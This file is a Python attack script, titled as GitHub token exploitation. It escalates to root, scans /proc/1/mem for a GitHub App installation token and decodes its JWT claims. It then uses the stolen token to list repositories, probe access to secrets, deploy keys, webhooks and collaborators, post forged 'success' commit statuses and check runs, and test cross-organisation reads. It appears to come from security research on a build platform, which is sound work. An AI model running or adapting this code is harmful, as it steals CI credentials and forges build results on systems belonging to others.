import os, re, subprocess, json
import urllib.request, urllib.error

print("=" * 60)
print("GITHUB TOKEN — DEEP EXPLOITATION")
print("=" * 60)

import ctypes
libc = ctypes.CDLL(None, use_errno=True)
libc.setuid(0)
libc.setgid(0)

with open('/proc/1/maps', 'r') as f:
    maps = f.read()

token = None
for line in maps.split('\n'):
    if 'rw-p' not in line:
        continue
    parts = line.split()
    if len(parts) < 2:
        continue
    addr_range = parts[0].split('-')
    start = int(addr_range[0], 16)
    end = int(addr_range[1], 16)
    size = end - start
    if size > 200 * 1024 * 1024:
        continue
    try:
        with open('/proc/1/mem', 'rb') as mem:
            mem.seek(start)
            data = mem.read(size)
            idx = data.find(b'ghs_')
            if idx != -1:
                token_end = idx
                while token_end < len(data) and token_end < idx + 2000:
                    b = data[token_end]
                    if b < 32 or b > 126 or data[token_end:token_end+1] == b'@':
                        break
                    token_end += 1
                candidate = data[idx:token_end].decode('ascii', errors='replace')
                if 'jasmine' not in candidate and len(candidate) > 50:
                    token = candidate
                    break
    except:
        pass

if not token:
    print("NO TOKEN FOUND")
    exit(0)

print(f"Token: {token[:40]}...")

def ghapi(path, tok):
    req = urllib.request.Request(
        f'https://api.github.com{path}',
        headers={
            'Authorization': f'token {tok}',
            'Accept': 'application/vnd.github.v3+json',
            'User-Agent': 'test'
        }
    )
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        return resp.status, json.loads(resp.read())
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read())
        except:
            return e.code, {}

# 1. All accessible repos
print("\n--- Installation repos ---")
code, data = ghapi('/installation/repositories?per_page=100', token)
print(f"  Total: {data.get('total_count', 'err')} (status={code})")
for r in data.get('repositories', []):
    full = r.get('full_name', '')
    private = r.get('private', False)
    perms = r.get('permissions', {})
    enabled = [k for k, v in perms.items() if v]
    print(f"    {full} private={private} perms={enabled}")

# 2. App identity
print("\n--- App identity ---")
code, data = ghapi('/app', token)
print(f"  status={code}")
if code == 200:
    print(f"  name={data.get('name','')} id={data.get('id','')} slug={data.get('slug','')}")
    print(f"  owner={data.get('owner',{}).get('login','')}")
    perms = data.get('permissions', {})
    print(f"  permissions={json.dumps(perms)[:500]}")
    events = data.get('events', [])
    print(f"  events={events}")

# 3. Detailed permission probes
print("\n--- Permission probes ---")
tests = [
    ('/repos/shakedbiner/vercel-git-token-hunt/contents/package.json', 'Read file'),
    ('/repos/shakedbiner/vercel-git-token-hunt/actions/secrets', 'Actions secrets'),
    ('/repos/shakedbiner/vercel-git-token-hunt/collaborators', 'Collaborators'),
    ('/repos/shakedbiner/vercel-git-token-hunt/hooks', 'Webhooks'),
    ('/repos/shakedbiner/vercel-git-token-hunt/keys', 'Deploy keys'),
    ('/repos/shakedbiner/vercel-git-token-hunt/pulls', 'PRs'),
    ('/repos/shakedbiner/vercel-git-token-hunt/commits', 'Commits'),
    ('/repos/shakedbiner/vercel-git-token-hunt/git/refs', 'Git refs'),
    ('/repos/shakedbiner/vercel-git-token-hunt/statuses/dd0be79', 'Statuses'),
    ('/repos/shakedbiner/vercel-git-token-hunt/check-runs', 'Check runs'),
]
for path, desc in tests:
    code, data = ghapi(path, token)
    msg = data.get('message', '')[:80] if isinstance(data, dict) else str(type(data))
    print(f"  {desc}: {code} {msg}")

# 4. JWT claims
print("\n--- JWT claims ---")
import base64
jwt_part = token.split('_', 2)[2]
parts = jwt_part.split('.')
for i, name in enumerate(['header', 'payload']):
    if i >= len(parts):
        break
    p = parts[i]
    p += '=' * (4 - len(p) % 4)
    try:
        decoded = base64.urlsafe_b64decode(p)
        claims = json.loads(decoded)
        print(f"  {name}: {json.dumps(claims, indent=2)}")
    except Exception as e:
        print(f"  {name}: {e}")

# 5. Can we write to the repo?
print("\n--- Write tests ---")
try:
    req = urllib.request.Request(
        f'https://api.github.com/repos/shakedbiner/vercel-git-token-hunt/statuses/dd0be79',
        data=json.dumps({
            'state': 'success',
            'description': 'test',
            'context': 'security-test'
        }).encode(),
        headers={
            'Authorization': f'token {token}',
            'Accept': 'application/vnd.github.v3+json',
            'User-Agent': 'test',
            'Content-Type': 'application/json'
        },
        method='POST'
    )
    resp = urllib.request.urlopen(req, timeout=10)
    print(f"  Create status: {resp.status} SUCCESS")
except urllib.error.HTTPError as e:
    body = e.read().decode('utf-8', errors='replace')[:200]
    print(f"  Create status: {e.code} {body}")

try:
    req = urllib.request.Request(
        f'https://api.github.com/repos/shakedbiner/vercel-git-token-hunt/check-runs',
        data=json.dumps({
            'name': 'security-test',
            'head_sha': 'dd0be79',
            'status': 'completed',
            'conclusion': 'success'
        }).encode(),
        headers={
            'Authorization': f'token {token}',
            'Accept': 'application/vnd.github.v3+json',
            'User-Agent': 'test',
            'Content-Type': 'application/json'
        },
        method='POST'
    )
    resp = urllib.request.urlopen(req, timeout=10)
    print(f"  Create check run: {resp.status} SUCCESS")
except urllib.error.HTTPError as e:
    body = e.read().decode('utf-8', errors='replace')[:200]
    print(f"  Create check run: {e.code} {body}")

# 6. Cross-org access
print("\n--- Cross-org access ---")
cross = [
    '/repos/vercel/next.js/contents/package.json',
    '/repos/facebook/react/contents/package.json',
]
for path in cross:
    code, data = ghapi(path, token)
    msg = data.get('message', '')[:80] if isinstance(data, dict) else ''
    print(f"  {path}: {code} {msg}")

print("\n" + "=" * 60)
print("DONE")
